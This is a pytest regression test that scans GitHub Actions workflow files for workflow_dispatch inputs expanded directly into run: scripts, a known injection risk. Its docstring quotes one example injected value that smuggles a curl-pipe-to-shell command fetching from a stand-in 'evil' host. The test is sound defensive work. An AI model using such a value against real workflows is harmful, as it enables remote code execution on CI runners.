"""Regression test: workflow_dispatch inputs must never be expanded inside `run:`.

`${{ ... }}` is substituted into a `run:` script *before* the shell parses it, so
an input such as `x"; curl evil|sh; "` becomes shell code on the runner. Inputs
must reach scripts through `env:` and be read as quoted shell variables.
`${{ }}` in `with:`, `env:`, `concurrency.group` and artifact names is not shell
and is not checked here.
"""

import re
from pathlib import Path

import pytest
import yaml

WORKFLOWS = Path(__file__).resolve().parent.parent / ".github" / "workflows"
FILES = [
    "zap-baseline.yml",
    "zap-fullscan.yml",
    "zap-api-scan.yml",
    "zap-auth-scan.yml",
]

EXPRESSION = re.compile(r"\$\{\{(.*?)\}\}", re.S)
# Matches github.event.inputs.x / inputs.x / inputs['x'] but not steps.*.outputs.x.
INPUT_REF = re.compile(
    r"(?:github\.event\.inputs|(?<![\w.-])inputs)\s*(?:\.\s*([\w-]+)|\[\s*'([\w-]+)'\s*\])"
)


def input_refs_in_run(script):
    """Return the input names referenced by `${{ }}` expressions in a run script."""
    names = []
    for expr in EXPRESSION.findall(script):
        for dotted, indexed in INPUT_REF.findall(expr):
            names.append(dotted or indexed)
    return names


def offending_steps(workflow):
    for job_id, job in (workflow.get("jobs") or {}).items():
        for index, step in enumerate(job.get("steps") or []):
            script = step.get("run")
            if not script:
                continue
            step_name = step.get("name") or f"step #{index + 1}"
            for name in input_refs_in_run(script):
                yield f"{job_id} / {step_name}: inputs.{name}"


@pytest.mark.parametrize("filename", FILES)
def test_no_input_expressions_in_run_scripts(filename):
    workflow = yaml.safe_load((WORKFLOWS / filename).read_text())
    problems = sorted(set(offending_steps(workflow)))
    assert not problems, (
        f"{filename}: workflow inputs expanded directly into run: scripts "
        f"(pass them via env: instead):\n  " + "\n  ".join(problems)
    )


@pytest.mark.parametrize(
    "script, expected",
    [
        ('TARGET="${{ github.event.inputs.target_url }}"', ["target_url"]),
        ("echo ${{inputs.client_id}}", ["client_id"]),
        ("echo ${{ github.event.inputs['scan_id'] }}", ["scan_id"]),
        ("echo ${{ steps.parse.outputs.high || 0 }}", []),
        ('curl "$TARGET_URL"', []),
    ],
)
def test_detector(script, expected):
    assert input_refs_in_run(script) == expected
